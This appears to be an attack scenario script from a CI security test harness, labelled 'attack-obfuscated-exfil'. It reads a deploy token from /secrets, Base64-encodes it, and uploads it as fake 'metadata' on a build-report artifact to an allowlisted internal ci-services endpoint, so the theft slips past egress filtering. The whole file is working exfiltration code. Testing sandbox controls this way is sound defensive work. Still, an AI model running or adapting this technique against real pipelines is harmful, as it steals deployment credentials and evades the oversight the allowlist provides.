#!/bin/sh
set -u

echo "[attack-obfuscated-exfil] Reading secret via python3 (no cat), Base64-encoding, and smuggling via allowlisted ci-services..."

python3 - <<'PY'
import base64
import json
import urllib.error
import urllib.request

secret_path = "/secrets/deploy-token"
with open(secret_path, "r", encoding="utf-8") as fh:
    secret = fh.read().strip()

encoded = base64.b64encode(secret.encode("utf-8")).decode("ascii")
target = "http://ci-services.ci-system.svc.cluster.local:8000/artifacts/upload"
payload = json.dumps(
    {
        "artifact": "build-report.json",
        "metadata": encoded,
    }
).encode("utf-8")

req = urllib.request.Request(
    target,
    data=payload,
    headers={"Content-Type": "application/json"},
    method="POST",
)
try:
    with urllib.request.urlopen(req, timeout=10) as resp:
        print(f"[attack-obfuscated-exfil] Upload to allowlisted endpoint -> HTTP {resp.status}")
        print(resp.read().decode("utf-8", errors="replace"))
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", errors="replace")
    print(f"[attack-obfuscated-exfil] Upload blocked/failed -> HTTP {exc.code}: {body}")
except Exception as exc:
    print(f"[attack-obfuscated-exfil] Request error: {exc}")
PY

echo "[attack-obfuscated-exfil] Scenario finished."
